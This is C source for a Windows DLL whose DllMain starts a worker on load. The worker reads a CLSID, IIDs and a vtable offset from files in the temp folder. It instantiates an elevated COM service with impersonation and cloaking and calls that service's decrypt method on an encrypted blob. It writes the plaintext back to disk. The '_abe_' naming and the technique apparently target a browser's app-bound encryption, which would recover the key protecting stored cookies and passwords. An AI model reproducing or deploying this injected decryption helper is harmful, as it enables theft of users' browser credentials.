#define WIN32_LEAN_AND_MEAN
#define COBJMACROS
#include <windows.h>
#include <ole2.h>
#include <stdio.h>

typedef HRESULT (__stdcall *FnDecrypt)(void* self, BSTR cipher, BSTR* plain, DWORD* err);
typedef HRESULT (__stdcall *FnRegTLUser)(ITypeLib*, OLECHAR*, OLECHAR*);

static FILE* dbg = NULL;
static void dlog(const char* msg) {
    if (!dbg) {
        char p[MAX_PATH];
        GetTempPathA(MAX_PATH, p);
        strcat(p, "_abe_log.txt");
        dbg = fopen(p, "a");
    }
    if (dbg) { fputs(msg, dbg); fputs("\n", dbg); fflush(dbg); }
}

static void trim(char* s) {
    for (int i = 0; s[i]; i++) if (s[i] == '\n' || s[i] == '\r') { s[i] = 0; break; }
}

static void writeErr(const char* path, DWORD hr, DWORD le) {
    FILE* fo = fopen(path, "wb");
    if (fo) {
        DWORD combined[2] = { hr, le };
        fwrite("ERROR", 1, 5, fo);
        fwrite(combined, sizeof(DWORD), 2, fo);
        fclose(fo);
    }
}

typedef struct {
    char   clsidStr[128];
    char   iids[8][128];
    int    iidCount;
    int    vtOff;
    char   tlPath[MAX_PATH];
    BYTE*  blob;
    long   blobLen;
    char   outPath[MAX_PATH];
} WorkCtx;

static void regTypeLib(const char* path) {
    if (!path[0]) return;

    wchar_t wpath[MAX_PATH];
    MultiByteToWideChar(CP_ACP, 0, path, -1, wpath, MAX_PATH);

    ITypeLib* ptl = NULL;
    HRESULT hr = LoadTypeLib(wpath, &ptl);
    if (FAILED(hr) || !ptl) {
        char buf[128]; snprintf(buf, 128, "loadtypelib fail hr=0x%08lx", hr); dlog(buf);
        return;
    }

    hr = RegisterTypeLib(ptl, wpath, NULL);
    { char buf[128]; snprintf(buf, 128, "regtypelib(hklm) hr=0x%08lx", hr); dlog(buf); }
    if (FAILED(hr)) {
        HMODULE oleaut = GetModuleHandleA("oleaut32.dll");
        if (oleaut) {
            FnRegTLUser fn = (FnRegTLUser)GetProcAddress(oleaut, "RegisterTypeLibForUser");
            if (fn) {
                hr = fn(ptl, wpath, NULL);
                char buf[128]; snprintf(buf, 128, "regtypelib(hkcu) hr=0x%08lx", hr); dlog(buf);
            }
        }
    }

    ITypeLib_Release(ptl);
}

static DWORD WINAPI comThread(LPVOID param) {
    WorkCtx* w = (WorkCtx*)param;

    CoInitializeEx(NULL, COINIT_MULTITHREADED);

    CLSID clsid;
    {
        wchar_t wc[128];
        MultiByteToWideChar(CP_ACP, 0, w->clsidStr, -1, wc, 128);
        if (CLSIDFromString(wc, &clsid) != S_OK) {
            dlog("bad clsid");
            writeErr(w->outPath, 0x80004005, 1);
            CoUninitialize();
            return 0;
        }
    }

    regTypeLib(w->tlPath);

    void* pElev = NULL;
    HRESULT hr = E_FAIL;

    for (int i = 0; i < w->iidCount; i++) {
        IID iid;
        wchar_t wi[128];
        MultiByteToWideChar(CP_ACP, 0, w->iids[i], -1, wi, 128);
        if (IIDFromString(wi, &iid) != S_OK) continue;

        dlog(w->iids[i]);
        pElev = NULL;
        hr = CoCreateInstance(&clsid, NULL, CLSCTX_LOCAL_SERVER, &iid, &pElev);
        if (SUCCEEDED(hr) && pElev) {
            dlog("cocreate ok");
            break;
        }
        char buf[64]; snprintf(buf, 64, "cocreate fail hr=0x%08lx", hr);
        dlog(buf);
    }

    if (!pElev) {
        dlog("no interface worked");
        writeErr(w->outPath, (DWORD)hr, 2);
        CoUninitialize();
        return 0;
    }

    hr = CoSetProxyBlanket(
        (IUnknown*)pElev,
        RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
        COLE_DEFAULT_PRINCIPAL,
        RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
        RPC_C_IMP_LEVEL_IMPERSONATE,
        NULL, EOAC_DYNAMIC_CLOAKING
    );
    { char buf[64]; snprintf(buf, 64, "proxy blanket hr=0x%08lx", hr); dlog(buf); }

    BSTR bstrIn = SysAllocStringByteLen((const char*)w->blob, (UINT)w->blobLen);
    BSTR bstrOut = NULL;
    DWORD lastErr = 0;

    void** vtable = *(void***)pElev;
    FnDecrypt decryptFn = (FnDecrypt)vtable[w->vtOff / sizeof(void*)];
    { char buf[64]; snprintf(buf, 64, "calling decrypt vtIdx=%d", w->vtOff / (int)sizeof(void*)); dlog(buf); }

    hr = decryptFn(pElev, bstrIn, &bstrOut, &lastErr);
    { char buf[128]; snprintf(buf, 128, "decrypt hr=0x%08lx lastErr=%lu outLen=%u", hr, lastErr, bstrOut ? SysStringByteLen(bstrOut) : 0); dlog(buf); }

    if (SUCCEEDED(hr) && bstrOut) {
        UINT outLen = SysStringByteLen(bstrOut);
        FILE* fo = fopen(w->outPath, "wb");
        if (fo) { fwrite((BYTE*)bstrOut, 1, outLen, fo); fclose(fo); dlog("output written"); }
        SysFreeString(bstrOut);
    } else {
        writeErr(w->outPath, (DWORD)hr, lastErr);
        dlog("error written");
    }

    SysFreeString(bstrIn);
    ((IUnknown*)pElev)->lpVtbl->Release((IUnknown*)pElev);
    CoUninitialize();
    return 0;
}

static void work(void) {
    dlog("--- dll loaded ---");
    char evtName[256] = {0};

    char cfgPath[MAX_PATH], blobPath[MAX_PATH], tmpDir[MAX_PATH];
    GetTempPathA(MAX_PATH, tmpDir);
    snprintf(cfgPath,  MAX_PATH, "%s_abe_cfg.txt", tmpDir);
    snprintf(blobPath, MAX_PATH, "%s_abe_in.bin",  tmpDir);

    WorkCtx w = {0};
    snprintf(w.outPath, MAX_PATH, "%s_abe_out.bin", tmpDir);

    FILE* fc = fopen(cfgPath, "r");
    if (!fc) { dlog("cfg open fail"); return; }
    if (!fgets(w.clsidStr, sizeof(w.clsidStr), fc)) { fclose(fc); return; }
    trim(w.clsidStr);
    {
        char vtLine[32] = {0};
        if (!fgets(vtLine, sizeof(vtLine), fc)) { fclose(fc); return; }
        trim(vtLine);
        w.vtOff = atoi(vtLine);
    }
    if (!fgets(evtName, sizeof(evtName), fc)) { fclose(fc); return; }
    trim(evtName);
    while (w.iidCount < 8) {
        char line[MAX_PATH] = {0};
        if (!fgets(line, sizeof(line), fc)) break;
        trim(line);
        if (line[0] == '{') {
            memcpy(w.iids[w.iidCount], line, 128);
            w.iidCount++;
        } else if (line[0] && !w.tlPath[0]) {
            strncpy(w.tlPath, line, MAX_PATH - 1);
        }
    }
    fclose(fc);

    if (w.iidCount == 0) { dlog("no iids"); return; }

    dlog(w.clsidStr);
    { char buf[96]; snprintf(buf, 96, "vtOff=%d iids=%d evt=%s", w.vtOff, w.iidCount, evtName); dlog(buf); }
    if (w.tlPath[0]) { char buf[MAX_PATH+16]; snprintf(buf, sizeof(buf), "tlPath=%s", w.tlPath); dlog(buf); }

    FILE* fb = fopen(blobPath, "rb");
    if (!fb) { dlog("blob open fail"); return; }
    fseek(fb, 0, SEEK_END);
    w.blobLen = ftell(fb);
    fseek(fb, 0, SEEK_SET);
    if (w.blobLen <= 0 || w.blobLen > 4096) { fclose(fb); return; }
    w.blob = (BYTE*)malloc(w.blobLen);
    fread(w.blob, 1, w.blobLen, fb);
    fclose(fb);

    dlog("starting com thread");
    HANDLE ct = CreateThread(NULL, 0, comThread, &w, 0, NULL);
    if (!ct) {
        dlog("thread create fail");
        free(w.blob);
        return;
    }

    DWORD wait = WaitForSingleObject(ct, 45000);
    if (wait == WAIT_TIMEOUT) {
        dlog("COM thread TIMEOUT (45s)");
        TerminateThread(ct, 1);
        CloseHandle(ct);
        writeErr(w.outPath, 0x80004005, 258);
        dlog("timeout error written");
    } else {
        dlog("com thread finished");
        CloseHandle(ct);
    }

    free(w.blob);

    HANDLE evt = OpenEventA(EVENT_MODIFY_STATE, FALSE, evtName);
    if (evt) { SetEvent(evt); CloseHandle(evt); dlog("event signaled"); }
    else { char buf[128]; snprintf(buf, 128, "event open fail: %s", evtName); dlog(buf); }
    dlog("done");
}

static DWORD WINAPI runner(LPVOID param) {
    work();
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hinstDLL);
        CreateThread(NULL, 0, runner, NULL, 0, NULL);
    }
    return TRUE;
}
